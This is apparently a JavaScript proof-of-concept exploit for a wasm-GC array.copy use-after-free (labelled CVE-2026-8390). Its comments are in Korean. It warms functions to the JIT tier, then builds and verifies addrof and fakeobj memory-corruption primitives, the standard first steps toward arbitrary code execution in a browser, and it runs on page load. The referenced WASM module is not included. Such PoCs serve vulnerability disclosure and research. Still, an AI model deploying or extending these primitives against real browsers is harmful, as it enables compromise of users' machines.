// CVE-2026-8390 PoC - wasm-GC array.copy UAF 로 addrof/fakeobj 를 확보하고
// fakeobj(addrof(o)) === o 로 프리미티브 동작을 확인한다.

const WARMUP_ITERS = 1_000_000;

function log(s) {
  try { document.getElementById("log").textContent += s + "\n"; } catch (e) {}
  try { console.log(s); } catch (e) {}
}

function run() {
  const inst = new WebAssembly.Instance(new WebAssembly.Module(WASM_MODULE), {});
  const raw_addrof = inst.exports.addrof;
  const raw_fakeobj = inst.exports.fakeobj;

  // do=0 으로 돌려 두 함수를 Ion 티어까지 올려 둔다. 이때는 UAF 를 건드리지 않는다.
  function warmup() {
    const o = {}, a = 0n;
    for (let i = 0; i < WARMUP_ITERS; i++) { raw_addrof(0, o); raw_fakeobj(0, a); }
  }

  function addrof(o) {
    for (let i = 0; i < 0x1000; i++) {
      const u = BigInt.asUintN(64, raw_addrof(1, o));
      if (u !== 0n) return u;   // array.copy 가 anyref 를 i64 로 읽어낸 순간
      warmup();                 // GC 창을 놓쳤으면 다시 데운다
    }
    throw new Error("addrof failed");
  }

  function fakeobj(a) {
    for (let i = 0; i < 0x1000; i++) {
      const v = raw_fakeobj(1, a);
      if (v !== null) return v;
      warmup();
    }
    throw new Error("fakeobj failed");
  }

  warmup();

  const victim = { tag: 0x31337, self: null };
  victim.self = victim;

  const a = addrof(victim);
  log("[*] addrof(victim) = 0x" + a.toString(16));

  const back = fakeobj(a);
  if (back === victim && back.tag === 0x31337) {
    log("[+] fakeobj(addrof(victim)) === victim");
    log("[+] array.copy use-after-free confirmed");
  } else {
    log("[-] round-trip mismatch");
  }
}

window.onload = run;
